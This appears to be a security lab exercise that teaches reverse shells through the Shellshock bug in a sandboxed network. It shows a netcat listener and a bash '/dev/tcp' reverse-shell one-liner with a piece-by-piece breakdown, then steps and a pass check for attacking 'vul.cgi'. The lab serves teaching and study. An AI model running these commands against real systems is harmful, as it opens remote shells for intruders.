The Shellshock vulnerability lets attackers run any command on the target machine. In real attacks, attackers often do not hard-code the command. They run a shell instead, and use it to run other commands for as long as the shell lives. For that they need a reverse shell. In this task you get one from the victim with the Shellshock attack.

A reverse shell is a shell process started on one machine, with its input and output controlled from a remote computer. The shell runs on the victim's machine, but it takes its input from the attacker's machine, and prints its output there too. It gives attackers a convenient way to run commands on a compromised machine.

### Guidelines: Creating a reverse shell

The key idea of a reverse shell is to redirect its standard input, output and error devices to a network connection. The shell then gets its input from the connection, and prints its output to the connection too. At the other end of the connection is a program the attacker runs. It displays whatever comes from the shell, and sends the shell whatever the attacker types.

Attackers commonly use `netcat` for this. Run with the `-l` option, it becomes a TCP server that listens for a connection on the port given. It prints whatever the client sends, and sends the client whatever its user types. In this experiment, `netcat` (`nc` for short) listens for a connection on port `9090` (look only at the first line for now):

```
Attacker(10.0.2.6):$ nc -nv -l 9090   <-- Waiting for reverse shell
Listening on 0.0.0.0 9090
Connection received on 10.0.2.5 39452
Server(10.0.2.5):$                    <-- Reverse shell from 10.0.2.5.
Server(10.0.2.5):$ ifconfig
ifconfig
enp0s3: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet 10.0.2.5  netmask 255.255.255.0  broadcast 10.0.2.255
        ...
```

The `nc` command blocks, waiting for a connection. Then this bash command runs directly on the Server machine (`10.0.2.5`), to emulate what attackers would run after compromising the server. It makes a TCP connection to the attacker machine's port 9090, and a reverse shell is created:

```
Server(10.0.2.5):$ /bin/bash -i > /dev/tcp/10.0.2.6/9090 0<&1 2>&1
```

In the output above, the shell prompt shows that the shell runs on the Server machine, and the `ifconfig` command confirms that the IP address is `10.0.2.5`, the Server machine's.

The bash command is the one that would normally run on a compromised server. Piece by piece:

- `/bin/bash -i`: the option `i` stands for interactive, meaning that the shell must be interactive (must provide a shell prompt).
- `> /dev/tcp/10.0.2.6/9090`: this redirects the shell's output device (`stdout`) to the TCP connection to `10.0.2.6`'s port `9090`. In Unix systems, `stdout`'s file descriptor is `1`.
- `0<&1`: file descriptor `0` is the standard input device (`stdin`). This option tells the system to use the standard output device as the standard input device. `stdout` already goes to the TCP connection, so the shell gets its input from the same connection.
- `2>&1`: file descriptor `2` is the standard error, `stderr`. This redirects the error output to `stdout`, which is the TCP connection.

In summary, `/bin/bash -i > /dev/tcp/10.0.2.6/9090 0<&1 2>&1` starts a `bash` shell on the server machine, with its input from a TCP connection, and its output to the same connection. When it runs on `10.0.2.5`, it connects back to the `netcat` process on `10.0.2.6`, as the `Connection received on 10.0.2.5 39452` line from `netcat` confirms.

### Getting the reverse shell

> **Note:** in this lab the attacker is this machine, `10.9.0.1`, and the server is `10.9.0.5`, where the example above has `10.0.2.6` and `10.0.2.5`.

1. In the second terminal tab, `seed@VM (2)`, run `nc -nv -l 9090`.
2. In the first tab, `seed@VM`, use the Shellshock attack on `vul.cgi` to make the server run a reverse shell that connects to `10.9.0.1`, port 9090.
3. Type commands into the reverse shell in `seed@VM (2)`. Keep it open while you press Check.

> **Check:** the Check passes while a process of the web server's user has a TCP connection open to `10.9.0.1`, port 9090. Keep the reverse shell open while you press Check.
